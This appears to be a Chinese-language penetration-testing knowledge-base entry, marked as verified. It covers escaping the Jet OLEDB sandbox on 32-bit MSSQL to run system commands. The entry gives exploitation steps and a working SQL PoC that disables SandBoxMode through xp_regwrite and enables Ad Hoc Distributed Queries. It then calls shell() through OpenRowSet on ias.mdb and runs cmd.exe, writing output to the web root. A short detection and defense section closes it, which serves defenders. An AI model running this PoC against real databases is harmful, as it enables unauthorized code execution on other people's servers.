---
id: web-generic-sqli-mssql-jet-oledb-sandbox-openrowset-command
title: MSSQL Jet OLEDB 沙盒逃逸：关闭 SandBoxMode 后用 OpenRowSet 调 Access Shell 函数执行命令
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-jet-oledb-sandbox-openrowset-command
aliases:
- Jet OLEDB 沙盒提权
- SandBoxMode 关闭
- OpenRowSet 执行命令
- ias.mdb shell 函数
- Ad Hoc Distributed Queries 命令执行
tags:
- sqli
- mssql
- ole-db
- jet
- sandbox-escape
- openrowset
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V795
  verified_at: '2026-11-15T01:58:51+08:00'
  notes: 已对照原文与全部33张图核对；32位系统/Jet4.0/沙盒关闭/Ad Hoc开关/ias.mdb与OpenRowSet shell()命令与原文逐项一致；原文该节未给执行结果截图，confidence medium 合理；未验证点：未在32位MSSQL复跑
---

## 一句话结论

拿到 SQL Server 的 DBA 权限、目标为 32 位系统且装有 Microsoft.Jet.OLEDB.4.0 时，可以先用 `xp_regwrite` 把 `HKLM\SoftWare\Microsoft\Jet\4.0\Engines\SandBoxMode` 设为 0、开启 Ad Hoc Distributed Queries，再用 `OpenRowSet` 打开 Access 数据库（如系统自带 ias.mdb）并执行其中的 `shell()` 函数，以 SQL Server 服务账户权限执行系统命令——这条路径不需要 xp_cmdshell 或 OLE 自动化。

## 原理

- Jet 4.0 是 Access 数据库的 OLE DB 提供程序（`Microsoft.Jet.OLEDB.4.0`）。它内置的表达式/宏引擎支持 VBA 函数，默认由注册表项 `SandBoxMode` 开启沙盒，禁止 `Shell` 等可能损坏数据或执行代码的函数。
- 把 `SandBoxMode` 设为 0 后，Jet 表达式引擎不再限制这些函数；SQL Server 通过 `OpenRowSet` 把一条查询交给 Jet 引擎执行，Jet 在查询表达式里调用 `shell()` 就会创建进程，命令以 SQL Server 服务账户身份运行。
- SQL Server 默认禁用 Ad Hoc Distributed Queries，需要 `sp_configure 'Ad Hoc Distributed Queries', 1` 并 `RECONFIGURE` 才能使用 `OpenRowSet` 访问外部 OLE DB 提供程序。
- ias.mdb 与 dnary.mdb 是 Windows Server 2003 的 `C:\Windows\System32\ias` 目录自带的 Access 数据库，可直接作为载体；之后的系统没有自带，需要自行上传 mdb 或通过 UNC 路径加载攻击者提供的文件。
- 限制条件：Jet 4.0 只有 32 位驱动，64 位 SQL Server 进程不能直接加载；SQL Server 服务进程不能降权（要能创建进程）；服务账户要能读注册表写入项；`xp_regwrite` 依赖 xpstar.dll。

## 触发条件

- 当前用户具有 DBA/sysadmin 权限，能执行 `sp_configure` 与 `xp_regwrite`。
- 目标为 32 位系统（或有可用的 32 位 Jet 提供程序加载路径），装有 Microsoft.Jet.OLEDB.4.0。
- SQL Server 服务进程未降权，服务账户具备创建进程与写注册表的权限。
- 沙盒模式当前未被强制锁定，Ad Hoc Distributed Queries 可开启。
- 有一个可用的 mdb 文件（系统自带 ias.mdb，或攻击者上传/UNC 指向的 mdb）。

## 利用步骤

1. 确认权限与位数：`SELECT IS_SRVROLEMEMBER('sysadmin')`、`SELECT @@version`，确认 32 位环境与 Jet 驱动存在。
2. 关闭 Jet 沙盒：用 `xp_regwrite` 写 `HKEY_LOCAL_MACHINE\SoftWare\Microsoft\Jet\4.0\Engines\SandBoxMode` 为 `REG_DWORD` 0。
3. 开启 Ad Hoc Distributed Queries：`sp_configure 'show advanced options',1; RECONFIGURE; sp_configure 'Ad Hoc Distributed Queries',1; RECONFIGURE`。
4. 选择 mdb：Windows Server 2003 用 `c:\Windows\System32\ias\ias.mdb`；其他系统先上传一个 mdb 或用 UNC 路径。
5. 执行命令：`Select * From OpenRowSet('Microsoft.Jet.OLEDB.4.0',';Database=<mdb路径>','select shell("<命令>")')`，把输出重定向到 Web 目录或可读位置。
6. 利用结束后恢复 `SandBoxMode` 与 Ad Hoc 配置（可选）。

## PoC

```sql
-- 1) 关闭 Jet 沙盒
EXEC master.dbo.xp_regwrite 'HKEY_LOCAL_MACHINE','SoftWare\Microsoft\Jet\4.0\Engines','SandBoxMode','REG_DWORD',0

-- 2) 开启 Ad Hoc Distributed Queries
EXEC sp_configure 'show advanced options', 1;RECONFIGURE;
EXEC sp_configure 'Ad Hoc Distributed Queries', 1;RECONFIGURE

-- 3) 用 Jet 表达式执行命令
Select * From OpenRowSet('Microsoft.Jet.OLEDB.4.0',';Database=c:\Windows\System32\ias\ias.mdb',
'select shell("C:\Windows\System32\cmd.exe /c whoami > C:\inetpub\wwwroot\result.txt")');
```

## 变体与关联

- 变体：mdb 路径换成攻击者上传的文件或 UNC 路径；`shell()` 换成其他 Jet 表达式；输出可以写入 Web 目录后用 HTTP 读取。
- 关联：[[web-generic-sqli-mssql-stacked-xp-cmdshell]]——xp_cmdshell 与 OLE 自动化被禁用/拦截时的另一条命令执行路径。
- 关联：[[pentest-persistence-mssql-xp-regwrite-registry]]——同用 xp_regwrite，但用于注册表持久化。
- 边界：64 位 SQL Server、未安装 Jet 4.0、服务账户降权、无法修改 HKLM 注册表、mdb 不可用时失效。

## 检测与防御

- 检测：注册表 `HKLM\SoftWare\Microsoft\Jet\4.0\Engines\SandBoxMode` 被改为 0；`sp_configure` 中 Ad Hoc Distributed Queries 被开启；查询日志出现 `OpenRowSet` 搭配 `Microsoft.Jet.OLEDB.4.0` 与 `shell(`。
- 检测：sqlservr.exe 派生 cmd.exe/其它子进程；Web 目录出现命令输出文件。
- 防御：生产环境关闭 Ad Hoc Distributed Queries 并用策略锁定；不需要时移除/禁用 Jet 4.0 提供程序；SQL Server 服务账户最小权限、禁止降权后的进程创建；监控注册表与 sp_configure 变更。
